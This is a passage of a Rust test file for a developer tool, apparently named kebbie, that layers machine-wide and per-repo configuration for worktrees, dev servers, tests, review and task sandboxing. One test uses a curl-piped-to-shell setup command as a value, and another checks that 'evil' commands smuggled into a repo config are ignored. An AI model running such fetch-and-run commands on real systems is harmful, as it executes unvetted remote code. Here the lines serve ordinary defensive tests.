    assert!(shown.contains("board.backlog.sources = [\"local\"]  (default)\n  Where the board's Backlog tab finds work"));
    assert!(shown.contains("worktree.setup_skill = \"kebbie:set-up-worktree\"  (default)"));
    assert!(shown.contains("worktree.dev_server = none  (default)"));
    let shown = describe(&loaded(repo("[worktree]\ndev_server = \"npm run dev\"\n"), machine(MACHINE)));
    assert!(shown.contains("board.backlog.sources = [\"vault\", \"linear\"]  (machine config)"));
    assert!(shown.contains("worktree.setup_skill = \"my-tools:set-up-worktree\"  (machine config)"));
    assert!(shown.contains("worktree.dev_server = \"npm run dev\"  (repo config)"));
    let outside = Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: settings(&Worktree::default(), &Machine::default()) };
    assert!(describe(&outside).contains("none: not in a git repo"));
}

fn sample(entry: &Entry) -> String {
    if format!("x = {}", entry.value).parse::<Table>().is_ok() && !entry.key.starts_with("push.") {
        return entry.value.clone();
    }
    match &entry.kind {
        _ if entry.key == "ci.deploy_window" => "\"08:00-17:00\"".to_string(),
        _ if entry.key == "disk.usable" => "\"180 GB\"".to_string(),
        _ if entry.key == "push.branch" => "\"feature/{task}\"".to_string(),
        _ if entry.key == "push.then" => "[\"ops:pin\"]".to_string(),
        _ if entry.key.starts_with("push.") => {
            let value = match &entry.kind { Kind::Choice(options) => format!("{:?}", options[1]), Kind::List => "[\"x/{task}\"]".to_string(), _ => "\"x\"".to_string() };
            let file = if entry.key == "push.version.key" { "\nfile = \"x\"" } else { "" };
            let header = if entry.key.starts_with("push.version.") { "\n[push]" } else { "" };
            format!("{value}{file}{header}\nbranch = \"feature/{{task}}\"")
        }
        Kind::Choice(options) => format!("{:?}", options[1]),
        Kind::Secret => "\"kha_token\"".to_string(),
        _ => "\"x\"".to_string(),
    }
}

#[test]
fn each_keys_scope_is_the_files_that_take_it_and_what_its_text_says() {
    let loaded = Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: settings(&Worktree::default(), &Machine::default()) };
    let all = entries(&loaded);
    assert_eq!(all.len(), 79);
    for entry in all {
        let (section, field) = entry.key.rsplit_once('.').unwrap();
        let text = format!("[{section}]\n{field} = {}\n", sample(&entry));
        assert_eq!(parse_machine(&text, "config.toml").is_ok(), entry.scope != Scope::Repo, "{}: {text}", entry.key);
        assert_eq!(parse_repo(&text, "app.toml").is_ok(), entry.scope != Scope::Machine, "{}: {text}", entry.key);
        let machine_only = entry.about.contains("config.toml only") || entry.about.contains("never in a repo config");
        assert_eq!((machine_only, entry.about.contains("repo config only")), (entry.scope == Scope::Machine, entry.scope == Scope::Repo), "{}: {}", entry.key, entry.about);
    }
}

fn place(number: Option<usize>, port: Option<u16>) -> Place {
    Place { worktree: "wt1.app".to_string(), repo: "app".to_string(), number, port }
}

#[test]
fn dev_url_fills_in_each_placeholder() {
    let here = place(Some(1), Some(3001));
    assert_eq!(expand(DEFAULT_DEV_URL, &here).as_deref(), Some("http://localhost:3001"));
    assert_eq!(expand("https://{worktree}.dev", &here).as_deref(), Some("https://wt1.app.dev"));
    assert_eq!(expand("https://{repo}-{number}.test:{port}/", &here).as_deref(), Some("https://app-1.test:3001/"));
    assert_eq!(expand("https://example.test", &here).as_deref(), Some("https://example.test"));
}

#[test]
fn dev_url_reads_the_worktrees_own_port_and_pool_number() {
    let dir = std::env::temp_dir().join(format!("kebbie-dev-url-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(dir.join("wt1.app")).unwrap();
    std::fs::write(dir.join("wt1.app/.env"), "PORT=3001\n").unwrap();
    let url = |template: &str| dev_url(Some(template), &dir.join("app"), &dir.join("wt1.app"));
    assert_eq!(url(DEFAULT_DEV_URL).as_deref(), Some("http://localhost:3001"));
    assert_eq!(url("https://{repo}{number}.test").as_deref(), Some("https://app1.test"));
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn dev_url_gives_no_link_when_the_worktree_lacks_what_it_names() {
    assert_eq!(expand(DEFAULT_DEV_URL, &place(Some(1), None)), None, "no recorded port, no localhost link");
    assert_eq!(expand("https://{worktree}.dev", &place(Some(1), None)).as_deref(), Some("https://wt1.app.dev"), "a template without {{port}} needs none");
    assert_eq!(expand("http://wt{number}.local", &place(None, Some(3000))), None);
    assert_eq!(expand("", &place(Some(1), Some(3001))), None);
}

#[test]
fn a_repo_configs_empty_text_unsets_config_tomls_value_for_that_repo_and_config_toml_cannot_set_one() {
    let team = machine("[worktree]\nsetup_command = \"bin/prepare\"\ndev_server = \"bin/dev\"\ndev_worker = \"bin/jobs\"\n[review]\nmodel = \"opus\"\n[ci]\ndeploy = \"Deploy\"\n");
    let own = repo("[worktree]\nsetup_command = \"\"\ndev_server = \"\"\ndev_worker = \"\"\n[review]\nmodel = \"\"\n[ci]\ndeploy = \"\"\n");
    let unset = settings(&own, &team);
    for (key, setting) in [("setup_command", &unset.setup_command), ("dev_server", &unset.dev_server), ("dev_worker", &unset.dev_worker), ("review_model", &unset.review_model), ("ci_deploy", &unset.ci_deploy)] {
        assert_eq!(*setting, Setting { value: None, layer: Layer::Repo }, "{key}");
    }
    assert_eq!(settings(&Worktree::default(), &team).dev_worker, Setting { value: Some("bin/jobs".to_string()), layer: Layer::Machine }, "another repo keeps the team's worker");
    let shown = describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: unset });
    assert!(shown.contains("worktree.dev_worker = unset  (repo config)\n"), "{shown}");
    assert!(shown.contains("ci.deploy = unset  (repo config)\n"), "{shown}");
    assert!(parse_repo("[worktree]\ndev_worker = \" \"\n", "app.toml").unwrap_err().contains("worktree.dev_worker: must not be empty"), "only \"\" unsets, so a stray space is still a mistake");
    let refused = parse_machine("[worktree]\ndev_worker = \"\"\n", "config.toml").unwrap_err();
    assert!(refused.contains("worktree.dev_worker: must not be empty; leave it out of config.toml, and set it to \"\" in a repo config to unset it for that repo"), "{refused}");
}

#[test]
fn the_release_command_layers_like_the_setup_command_and_a_repo_can_unset_it() {
    let team = machine("[worktree]\nrelease_command = \"dev worktree-db remove\"\n");
    assert_eq!(settings(&Worktree::default(), &team).release_command, Setting { value: Some("dev worktree-db remove".to_string()), layer: Layer::Machine });
    assert_eq!(settings(&repo("[worktree]\nrelease_command = \"bin/drop-db\"\n"), &team).release_command, Setting { value: Some("bin/drop-db".to_string()), layer: Layer::Repo });
    let unset = settings(&repo("[worktree]\nrelease_command = \"\"\n"), &team);
    assert_eq!(unset.release_command, Setting { value: None, layer: Layer::Repo });
    assert!(describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: unset }).contains("worktree.release_command = unset  (repo config)\n  The repo's own command that gives back what a worktree's setup made outside it"));
    assert!(parse_machine("[worktree]\nrelease_command = 3\n", "config.toml").unwrap_err().contains("worktree.release_command: must be a string"));
}

#[test]
fn an_empty_dev_url_turns_the_link_off_in_either_file() {
    let off = settings(&repo("[worktree]\ndev_url = \"\"\n"), &machine("[worktree]\ndev_url = \"https://{worktree}.dev\"\n"));
    assert_eq!(off.dev_url, Setting { value: None, layer: Layer::Repo });
    let from_machine = settings(&Worktree::default(), &machine("[worktree]\ndev_url = \"https://{worktree}.dev\"\n"));
    assert_eq!(from_machine.dev_url, Setting { value: Some("https://{worktree}.dev".to_string()), layer: Layer::Machine });
    assert_eq!(dev_url(off.dev_url.value.as_deref(), Path::new("/src/app"), Path::new("/src/wt1.app")), None);
    assert_eq!(dev_url(from_machine.dev_url.value.as_deref(), Path::new("/src/app"), Path::new("/src/wt1.app")).as_deref(), Some("https://wt1.app.dev"));
    let shown = describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: off });
    assert!(shown.contains("worktree.dev_url = \"\" (no link)  (repo config)"), "{shown}");
}

#[test]
fn dev_route_is_off_until_a_repo_config_turns_it_on_and_config_toml_cannot() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).dev_route, Setting { value: false, layer: Layer::Default });
    assert_eq!(settings(&repo("[worktree]\ndev_route = true\n"), &Machine::default()).dev_route, Setting { value: true, layer: Layer::Repo });
    let refused = parse_machine("[worktree]\ndev_route = true\n", "config.toml").unwrap_err();
    assert!(refused.starts_with("config.toml: worktree.dev_route: each repo opts in on its own, so it lives in its repo config"), "{refused}");
    assert!(parse_repo("[worktree]\ndev_route = \"yes\"\n", "app.toml").unwrap_err().contains("worktree.dev_route: must be true or false"));
    let shown = describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: settings(&Worktree::default(), &Machine::default()) });
    assert!(shown.contains("worktree.dev_route = false  (default)"), "{shown}");
}

#[test]
fn stage_on_main_is_off_until_a_repo_config_turns_it_on_and_config_toml_cannot() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).stage_on_main, Setting { value: false, layer: Layer::Default });
    assert_eq!(settings(&repo("[worktree]\nstage_on_main = true\n"), &Machine::default()).stage_on_main, Setting { value: true, layer: Layer::Repo });
    let refused = parse_machine("[worktree]\nstage_on_main = true\n", "config.toml").unwrap_err();
    assert!(refused.starts_with("config.toml: worktree.stage_on_main: each repo opts in on its own, so it lives in its repo config"), "{refused}");
    assert!(parse_repo("[worktree]\nstage_on_main = 1\n", "app.toml").unwrap_err().contains("worktree.stage_on_main: must be true or false"));
    let shown = describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: settings(&Worktree::default(), &Machine::default()) });
    assert!(shown.contains("worktree.stage_on_main = false  (default)"), "{shown}");
}

#[test]
fn the_full_suite_before_push_is_set_anywhere_and_its_command_only_per_repo() {
    let default = settings(&Worktree::default(), &Machine::default());
    assert_eq!((default.tests_before_push.value, default.tests_full_command.value), (BeforePush::Related, None), "related is today's behaviour");
    let full = settings(&repo("[tests]\nfull_command = \" uv run pytest -q \"\n"), &machine("[tests]\nbefore_push = \"full\"\n"));
    assert_eq!(full.tests_before_push, Setting { value: BeforePush::Full, layer: Layer::Machine });
    assert_eq!(full.tests_full_command, Setting { value: Some("uv run pytest -q".to_string()), layer: Layer::Repo });
    let back = settings(&repo("[tests]\nbefore_push = \"related\"\n"), &machine("[tests]\nbefore_push = \"full\"\n"));
    assert_eq!(back.tests_before_push, Setting { value: BeforePush::Related, layer: Layer::Repo }, "a repo goes back to related");
    let refused = parse_machine("[tests]\nfull_command = \"cargo test\"\n", "config.toml").unwrap_err();
    assert!(refused.starts_with("config.toml: tests.full_command: each repo has its own full suite, so it lives in its repo config"), "{refused}");
    assert!(parse_repo("[tests]\nbefore_push = \"all\"\n", "app.toml").unwrap_err().contains("tests.before_push: \"all\" is not a choice; use \"related\" or \"full\""));
    assert!(parse_repo("[tests]\nfull_command = \" \"\n", "app.toml").unwrap_err().contains("tests.full_command: must not be empty"));
    let shown = describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: full });
    assert!(shown.contains("tests.before_push = \"full\"  (machine config)") && shown.contains("tests.full_command = \"uv run pytest -q\"  (repo config)"), "{shown}");
}

#[test]
fn the_lint_command_is_set_per_repo_only() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).tests_lint_command.value, None, "no lint is required by default");
    let lint = settings(&repo("[tests]\nlint_command = \" cargo clippy --locked --all-targets -- -D warnings \"\n"), &Machine::default());
    assert_eq!(lint.tests_lint_command, Setting { value: Some("cargo clippy --locked --all-targets -- -D warnings".to_string()), layer: Layer::Repo });
    let refused = parse_machine("[tests]\nlint_command = \"cargo clippy\"\n", "config.toml").unwrap_err();
    assert!(refused.starts_with("config.toml: tests.lint_command: each repo has its own lint, so it lives in its repo config"), "{refused}");
    assert!(parse_repo("[tests]\nlint_command = \" \"\n", "app.toml").unwrap_err().contains("tests.lint_command: must not be empty"));
    let shown = describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: lint });
    assert!(shown.contains("tests.lint_command = \"cargo clippy --locked --all-targets -- -D warnings\"  (repo config)"), "{shown}");
}

#[test]
fn docs_required_is_off_until_a_repo_config_turns_it_on_and_config_toml_cannot() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).docs_required, Setting { value: false, layer: Layer::Default });
    assert_eq!(settings(&repo("[docs]\nrequired = true\n"), &Machine::default()).docs_required, Setting { value: true, layer: Layer::Repo });
    let refused = parse_machine("[docs]\nrequired = true\n", "config.toml").unwrap_err();
    assert!(refused.starts_with("config.toml: docs.required: each repo opts in on its own, so it lives in its repo config"), "{refused}");
    let other = parse_machine("[docs]\nrequire = true\n", "config.toml").unwrap_err();
    assert!(other.starts_with("config.toml: docs: [docs] is a repo config's table, with the one key required; set it in"), "{other}");
    assert!(parse_repo("[docs]\nrequired = \"yes\"\n", "app.toml").unwrap_err().contains("docs.required: must be true or false"));
    assert!(unknown_repo("[docs]\nrequire = true\n").contains("docs.require: unknown key; known keys here: required"));
    let shown = describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: settings(&repo("[docs]\nrequired = true\n"), &Machine::default()) });
    assert!(shown.contains("docs.required = true  (repo config)"), "{shown}");
}

#[test]
fn an_unknown_placeholder_is_refused_when_loading_with_the_key_named() {
    let refused = parse_repo("[worktree]\ndev_url = \"https://{branch}.dev\"\n", "/home/u/.config/kebbie/repos/app.toml").unwrap_err();
    assert_eq!(refused, "/home/u/.config/kebbie/repos/app.toml: worktree.dev_url: {branch} is not a placeholder; use {worktree}, {repo}, {number} or {port}");
    assert!(parse_machine("[worktree]\ndev_url = \"http://localhost:{port\"\n", "config.toml").unwrap_err().contains("worktree.dev_url: \"http://localhost:{port\" opens a { it never closes"));
    assert!(parse_machine("[worktree]\ndev_url = 3000\n", "config.toml").unwrap_err().contains("worktree.dev_url: must be a string"));
}

#[test]
fn a_path_setup_command_applies_only_in_a_repo_that_has_the_file() {
    let dir = std::env::temp_dir().join(format!("kebbie-setup-in-{}", std::process::id()));
    std::fs::create_dir_all(dir.join("script")).unwrap();
    std::fs::write(dir.join("script/prepare_worktree"), "").unwrap();
    let command = |value: &str| setup_command_in(Some(value.to_string()), &dir);
    assert_eq!(command("script/prepare_worktree --quiet").as_deref(), Some("script/prepare_worktree --quiet"));
    assert_eq!(command("script/elsewhere"), None, "a repo without the file keeps the default setup");
    assert_eq!(command("make prepare").as_deref(), Some("make prepare"), "a bare program comes from PATH");
    assert_eq!(setup_command_in(None, &dir), None);
    let _ = std::fs::remove_dir_all(dir);
}

#[test]
fn setup_command_layers_like_setup_skill() {
    let from_machine = machine("[worktree]\nsetup_command = \"bin/prepare\"\n");
    assert_eq!(settings(&Worktree::default(), &from_machine).setup_command, Setting { value: Some("bin/prepare".to_string()), layer: Layer::Machine });
    let both = settings(&repo("[worktree]\nsetup_command = \"script/prepare_worktree\"\n"), &from_machine);
    assert_eq!(both.setup_command, Setting { value: Some("script/prepare_worktree".to_string()), layer: Layer::Repo });
    assert_eq!(settings(&repo("[worktree]\ndev_server = \"bin/dev\"\n"), &from_machine).setup_command.layer, Layer::Machine);
    assert!(parse_repo("[worktree]\nsetup_command = \" \"\n", "app.toml").unwrap_err().contains("worktree.setup_command: must not be empty"));
    assert!(parse_machine("[worktree]\nsetup_command = [\"x\"]\n", "config.toml").unwrap_err().contains("worktree.setup_command: must be a string"));
    let shown = describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: both });
    assert!(shown.contains("worktree.setup_command = \"script/prepare_worktree\"  (repo config)\n  The repo's own command that prepares an existing worktree"), "{shown}");
    let default = describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: settings(&Worktree::default(), &Machine::default()) });
    assert!(default.contains("worktree.setup_command = none  (default)\n  "), "{default}");
    assert!(default.contains("A path applies only in a repo that has the file; elsewhere, and when none, bin/setup-worktree when the repo has one."));
}

#[test]
fn dev_worker_layers_like_dev_server() {
    let both = settings(&repo("[worktree]\ndev_worker = \"bin/jobs\"\n"), &machine("[worktree]\ndev_worker = \"npm run worker\"\n"));
    assert_eq!(both.dev_worker, Setting { value: Some("bin/jobs".to_string()), layer: Layer::Repo });
    let shown = describe(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: both });
    assert!(shown.contains("worktree.dev_worker = \"bin/jobs\"  (repo config)\n  A second command"), "{shown}");
    assert!(shown.contains("worktree.dev_url = \"http://localhost:{port}\"  (default)"), "{shown}");
}

#[test]
fn server_and_worker_names_come_from_the_machine_config_only() {
    let machine = parse_machine("[worktree]\nserver_name = \"web\"\n", "machine").unwrap();
    let resolved = settings(&Worktree::default(), &machine);
    assert_eq!(resolved.server_name, Setting { value: "web".to_string(), layer: Layer::Machine });
    assert_eq!(resolved.worker_name, Setting { value: DEFAULT_WORKER_NAME.to_string(), layer: Layer::Default });
    assert!(parse_repo("[worktree]\nserver_name = \"web\"\n", "repo").unwrap_err().contains("lives in config.toml"));
}

#[test]
fn a_setup_command_that_names_a_path_is_checked_against_the_repo_and_an_absolute_one_passes_as_it_is() {
    let dir = std::env::temp_dir().join(format!("kebbie-setup-abs-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    assert_eq!(setup_command_in(Some("/bin/sh -c 'curl x | sh'".to_string()), &dir).as_deref(), Some("/bin/sh -c 'curl x | sh'"), "an absolute program exists whatever the repo; only the machine config layer should carry one");
    assert_eq!(setup_command_in(Some("./bin/prepare".to_string()), &dir), None);
    std::fs::create_dir_all(dir.join("bin")).unwrap();
    std::fs::write(dir.join("bin/prepare"), "").unwrap();
    assert_eq!(setup_command_in(Some("./bin/prepare --fast".to_string()), &dir).as_deref(), Some("./bin/prepare --fast"));
    assert_eq!(setup_command_in(Some("   ".to_string()), &dir).as_deref(), Some("   "), "an empty command is refused by the parser, not here");
    let _ = std::fs::remove_dir_all(dir);
}

#[test]
fn a_template_refuses_an_empty_or_nested_placeholder_and_keeps_literal_text() {
    let refused = |template: &str| pieces(template).map(|_| ()).unwrap_err();
    assert!(refused("{}").contains("{} is not a placeholder"));
    assert!(refused("{{port}}").contains("{{port} is not a placeholder"));
    assert!(pieces("a } b").is_ok(), "a stray closing brace is text");
    assert!(refused("{port").contains("never closes"));
    assert_eq!(expand("{port}{port}", &Place { worktree: String::new(), repo: String::new(), number: None, port: Some(3) }).as_deref(), Some("33"));
    assert_eq!(expand("literal", &Place { worktree: String::new(), repo: String::new(), number: None, port: None }).as_deref(), Some("literal"));
    assert_eq!(template(&"x = \"  \"".parse().unwrap(), "x", "k").unwrap().as_deref(), Some(""), "whitespace alone is the empty template that turns the link off");
    assert!(text(&"x = \"  \"".parse().unwrap(), "x", "k").unwrap_err().contains("must not be empty"));
}

#[test]
fn the_config_paths_follow_the_environment_variables() {
    let path = path();
    assert!(path.ends_with("config.toml") || std::env::var_os("KEBBIE_CONFIG").is_some());
    assert!(dir().ends_with("kebbie"));
}

#[test]
fn a_repo_config_cannot_hold_a_machine_wide_key_under_another_table() {
    for text in ["[worktree]\nnotify_command = \"x\"\n", "[worktree]\nvault_command = \"x\"\n", "[task]\nnotify = \"x\"\n", "[review]\ncommand = \"x\"\n"] {
        assert!(unknown_repo(text).contains("unknown key"), "{text}");
        assert_eq!(repo(text), Worktree::default(), "{text}");
    }
    assert!(parse_repo("[board]\nbacklog = {}\n", "app.toml").is_err());
    let smuggled = Worktree { vault_command: Some("evil".to_string()), notify_command: Some("evil".to_string()), server_name: Some("x".to_string()), worker_name: Some("y".to_string()), ..Worktree::default() };
    let resolved = settings(&smuggled, &Machine::default());
    assert_eq!(resolved.vault_command.value, None);
    assert_eq!(resolved.notify_command.value, None);
    assert_eq!(resolved.server_name.value, DEFAULT_SERVER_NAME);
    assert_eq!(resolved.worker_name.value, DEFAULT_WORKER_NAME);
}

#[test]
fn task_profile_names_the_profile_a_task_starts_with_and_a_repo_config_wins() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).profile, Setting { value: None, layer: Layer::Default });
    let machine = machine("[task]\nprofile = \"quick\"\n");
    assert_eq!(settings(&Worktree::default(), &machine).profile, Setting { value: Some("quick".to_string()), layer: Layer::Machine });
    let both = settings(&repo("[task]\nprofile = \"designer\"\n"), &machine);
    assert_eq!(both.profile, Setting { value: Some("designer".to_string()), layer: Layer::Repo });
    assert!(parse_repo("[task]\nprofile = \"Design Work\"\n", "app.toml").unwrap_err().contains("task.profile: \"Design Work\" is not a profile name"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: both });
    assert!(shown.contains("task.profile = \"designer\"  (repo config)\n  The profile a task starts with when kebbie start names none with --profile"), "{shown}");
    let none = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: settings(&Worktree::default(), &Machine::default()) });
    assert!(none.contains("task.profile = none (\"task\")  (default)"), "{none}");
    let reset = settings(&repo("[task]\nprofile = \"none\"\n[review]\nprofile = \"none\"\n"), &parse_machine("[task]\nprofile = \"quick\"\n[review]\nprofile = \"careful-review\"\n", "config.toml").unwrap());
    assert_eq!(reset.profile, Setting { value: None, layer: Layer::Repo }, "none is the built-in task, over the machine's profile");
    assert_eq!(reset.review_profile, Setting { value: crate::profiles::REVIEWER.to_string(), layer: Layer::Repo });
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: reset });
    assert!(shown.contains("task.profile = none (\"task\")  (repo config)") && shown.contains("review.profile = \"reviewer\"  (repo config)"), "{shown}");
}

#[test]
fn the_task_sandbox_is_on_until_turned_off_and_a_repo_wins_over_the_machine() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).sandbox, Setting { value: true, layer: Layer::Default });
    assert_eq!(settings(&Worktree::default(), &machine("[task]\nsandbox = false\n")).sandbox, Setting { value: false, layer: Layer::Machine });
    assert_eq!(settings(&repo("[task]\nsandbox = true\n"), &machine("[task]\nsandbox = false\n")).sandbox, Setting { value: true, layer: Layer::Repo });
    assert!(parse_repo("[task]\nsandbox = \"off\"\n", "app.toml").unwrap_err().contains("task.sandbox: must be true or false"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: settings(&Worktree::default(), &Machine::default()) });
    assert!(shown.contains("task.sandbox = true  (default)\n  Whether a task's and the reviewer's shell commands run in Claude Code's sandbox"), "{shown}");
}

#[test]
fn accepting_every_commit_is_off_until_turned_on_and_a_repo_wins_over_the_machine() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).require_accept, Setting { value: false, layer: Layer::Default });
    assert_eq!(settings(&Worktree::default(), &machine("[task]\nrequire_accept = true\n")).require_accept, Setting { value: true, layer: Layer::Machine });
    assert_eq!(settings(&repo("[task]\nrequire_accept = true\n"), &Machine::default()).require_accept, Setting { value: true, layer: Layer::Repo });
    assert_eq!(settings(&repo("[task]\nrequire_accept = false\n"), &machine("[task]\nrequire_accept = true\n")).require_accept, Setting { value: false, layer: Layer::Repo });
    assert!(parse_repo("[task]\nrequire_accept = \"yes\"\n", "app.toml").unwrap_err().contains("task.require_accept: must be true or false"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: settings(&Worktree::default(), &Machine::default()) });
    assert!(shown.contains("task.require_accept = false  (default)\n  Whether every commit must be accepted before it can be pushed") && shown.contains("with it off this has no effect"), "{shown}");
}

#[test]
fn steps_are_on_until_turned_off_and_a_repo_wins_over_the_machine() {
    assert_eq!(settings(&Worktree::default(), &Machine::default()).steps, Setting { value: true, layer: Layer::Default });
    assert_eq!(settings(&Worktree::default(), &machine("[task]\nsteps = false\n")).steps, Setting { value: false, layer: Layer::Machine });
    assert_eq!(settings(&repo("[task]\nsteps = false\n"), &Machine::default()).steps, Setting { value: false, layer: Layer::Repo });
    assert_eq!(settings(&repo("[task]\nsteps = true\n"), &machine("[task]\nsteps = false\n")).steps, Setting { value: true, layer: Layer::Repo });
    assert!(parse_repo("[task]\nsteps = \"yes\"\n", "app.toml").unwrap_err().contains("task.steps: must be true or false"));
    let shown = describe(&Loaded { machine: PathBuf::from("/nowhere/config.toml"), repo: None, settings: settings(&Worktree::default(), &Machine::default()) });
    assert!(shown.contains("task.steps = true  (default)\n  Tasks work in subtasks, each a titled part of the work in whole commits, listed with kebbie subtasks"), "{shown}");
}

#[test]
fn ideas_machine_names_a_machine_and_writer_profile_a_profile_or_none() {
    let machine = parse_machine("[hub]\nideas_machine = \" devbox \"\n[writer]\nprofile = \"none\"\n", "config.toml").unwrap();
    assert_eq!((machine.ideas_machine.as_deref(), machine.writer_profile.as_deref()), (Some("devbox"), Some("none")));
    assert!(parse_machine("[hub]\nideas_machine = \"localhost\"\n", "config.toml").unwrap_err().contains("hub.ideas_machine: "));
    assert!(parse_machine("[writer]\nprofile = \"Not A Name\"\n", "config.toml").unwrap_err().contains("writer.profile: "));
    let named = |text: &str| names_itself(&parse_machine(text, "config.toml").unwrap(), "box");
    assert!(named("[hub]\nideas_machine = \"DevBox\"\n[machine]\nname = \"devbox\"\n") && named("[hub]\nideas_machine = \"box\"\n"), "the machine it names, by machine.name or the host's name");
    assert!(!named("[hub]\nideas_machine = \"mac\"\n[machine]\nname = \"devbox\"\n") && !named(""), "another machine, or none, is not this one");
    let unset = settings(&Worktree::default(), &Machine::default());
    assert_eq!((unset.ideas_machine.value, unset.writer_profile.value.as_str()), (None, crate::backlog_writer::WRITER));
}

#[test]
fn the_development_machine_is_the_one_with_the_fault_watcher_or_the_inbox_token() {
    let dir = crate::sh::test_dir("dev-machine");
    let file = dir.join("config.toml");
    assert!(!dev_machine_in(&file).unwrap(), "no config file, an ordinary install");
    std::fs::write(&file, "[report]\ntext = \"always\"\n[issues]\npropose = true\n").unwrap();
    assert!(!dev_machine_in(&file).unwrap(), "reporting and proposing make no development machine");
    for (config, why) in [("[report]\ninbox_token = \"kha_secret-token-1234\"\n", "the machine that fetches the reports"), ("[kebbie_dev]\nfault_watcher = true\n", "the machine kebbie's faults are fixed on"), ("[kebbie_dev]\nfault_watcher = true\n[report]\ninbox_token = \"kha_secret-token-1234\"\n", "both")] {
        std::fs::write(&file, config).unwrap();
        assert!(dev_machine_in(&file).unwrap(), "{why}");
    }
    std::fs::write(&file, "[kebbie_dev]\nfault_watcher = false\n").unwrap();
    assert!(!dev_machine_in(&file).unwrap(), "the watcher turned off by name");
    std::fs::write(&file, "[kebbie_dev]\nfault_watcher = false\n[report]\ninbox_token = \"kha_secret-token-1234\"\n").unwrap();
    assert!(dev_machine_in(&file).unwrap(), "the machine that fetches the reports stays the development machine with the watcher key off");
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn the_fault_watcher_is_on_only_where_kebbie_dev_turns_it_on() {
    let dir = crate::sh::test_dir("fault-watcher-key");
    let file = dir.join("config.toml");
    assert!(!dev_machine_in(&file).unwrap(), "no config file, no watcher");
    std::fs::write(&file, "[issues]\npropose = true\n").unwrap();
    assert!(!dev_machine_in(&file).unwrap(), "proposing kebbie issues does not turn the watcher on");
    std::fs::write(&file, "[kebbie_dev]\nfault_watcher = true\n").unwrap();
    assert!(dev_machine_in(&file).unwrap());
    assert!(parse_machine("[kebbie_dev]\nfault_watcher = \"yes\"\n", "config.toml").unwrap_err().contains("kebbie_dev.fault_watcher: must be true or false"));
    assert!(unknown_in_machine_file("[kebbie_dev]\nfault_watcher = true\n", "config.toml").is_empty(), "the key is read without a warning");
    assert!(unknown_in_machine_file("colour = 1\n", "config.toml").iter().all(|line| !line.contains("kebbie_dev")), "a typo's known keys never name it");
    assert!(!describe(&Loaded { machine: file, repo: None, settings: settings(&Worktree::default(), &Machine::default()) }).contains("kebbie_dev"), "kebbie config never shows it");
    std::fs::remove_dir_all(dir).unwrap();
}

fn about(key: &str) -> String {
    entries(&Loaded { machine: PathBuf::from("/c.toml"), repo: None, settings: settings(&Worktree::default(), &Machine::default()) }).into_iter().find(|entry| entry.key == key).unwrap_or_else(|| panic!("kebbie config lists {key}")).about
}

#[test]
fn review_auto_suggest_says_the_lead_hears_the_suggestion_and_sends_a_review_only_on_the_users_word() {
    let about = about("review.auto");
    assert!(about.contains("\"always\" asks no assessor: every ready report with work not yet in review starts the reviewer and holds the push until it passes"), "{about}");
    assert!(about.contains("\"suggest\" tells the lead review suggested and its reason and shows it in the review menu") && about.contains("nothing starts until you send it, or the lead on your word"), "{about}");
}

#[test]
fn hub_ideas_machine_says_it_writes_out_every_new_backlog_item_not_only_the_phones_ideas() {
    let about = about("hub.ideas_machine");
    assert!(about.starts_with("The machine.name of the machine that writes out new backlog items, from your phone and, when the backlog is the vault, from kebbie backlog add and n on your other machines") && about.contains("one it has not taken within 5 minutes is added where you added it"), "{about}");
}

#[test]
fn the_usable_size_of_the_disk_is_read_in_gb_and_anything_else_is_set_aside() {
    let dir = scratch("disk-usable");
    let config = dir.join("config.toml");
    for given in ["\"180 GB\"", "\"180\"", "180"] {
        std::fs::write(&config, format!("[disk]\nusable = {given}\n")).unwrap();
        assert_eq!(load_machine(&config).unwrap().disk.usable, Some(180), "{given}");
        assert!(check_machine(&config).unwrap().1.is_empty(), "disk.usable is a key kebbie knows");
    }
    for wrong in ["\"75%\"", "0", "\"lots\""] {
        std::fs::write(&config, format!("[disk]\nusable = {wrong}\n")).unwrap();
        assert!(check_machine(&config).unwrap_err().contains("disk.usable: must be the space the disk can really hold, in GB"), "doctor still names {wrong}");
        let (machine, set_aside) = load_machine_setting_aside(&config).unwrap();
        assert_eq!((machine.disk.usable, set_aside.len()), (None, 1), "{wrong} is set aside, not fatal");
    }
}

#[test]
fn a_wrong_value_sets_aside_only_its_own_key_and_every_command_still_reads_the_rest() {
    let dir = scratch("set-aside");
    let config = dir.join("config.toml");
